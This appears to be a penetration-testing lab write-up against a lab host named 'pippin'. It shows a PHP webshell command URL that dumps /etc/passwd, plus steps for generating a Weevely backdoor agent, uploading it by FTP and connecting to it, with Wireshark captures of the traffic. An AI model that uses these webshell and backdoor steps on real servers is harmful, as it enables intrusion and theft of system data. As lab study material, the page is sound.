# Lab

## Target pippin with a traditional webshell to dump /etc/passwd

```bash
http://10.0.5.25/upload/shell.php?cmd=cat+/etc/passwd
```
<img width="637" height="448" alt="image" src="https://github.com/user-attachments/assets/28cc909a-0515-4702-a3be-6022687e9376" />

### Wireshark Capture 

<img width="1170" height="589" alt="image" src="https://github.com/user-attachments/assets/1e64b843-0456-4380-8f55-8a9a6ef10f6d" />

## Weevely 

Weevely is a stealthy PHP webshell tool used in penetration testing that generates an obfuscated PHP agent uploaded to a target server, allowing an attacker to remotely execute commands through an encrypted, backdoor shell session. Unlike simple webshells, its traffic is encoded so it blends in with normal HTTP traffic and evades basic IDS/IPS detection.


### Generate your password

```bash
weevely generate <your_password> ~/webshell/champ_agent.php
```

### Upload the champ_agent.php file to pippin

```bash
ftp 10.0.5.25
cd upload 
put champ_agent.php
```

### Connect with weevely 

```bash
weevely http://10.0.5.25/upload/champ_agent.php <yourpassword>
```

<img width="1041" height="494" alt="image" src="https://github.com/user-attachments/assets/c5a5cda3-9e4e-40fd-87fb-b4a2b7923f36" />


### Use weevely to dump /etc/passwd

```bash
cat /etc/passwd
```

<img width="633" height="428" alt="image" src="https://github.com/user-attachments/assets/aeef0073-7c11-4486-bab1-4857aedbf38d" />

#### Wireshark Capture

<img width="1155" height="650" alt="image" src="https://github.com/user-attachments/assets/58f5bac8-219f-4100-b3c8-22639e0e0d2f" />


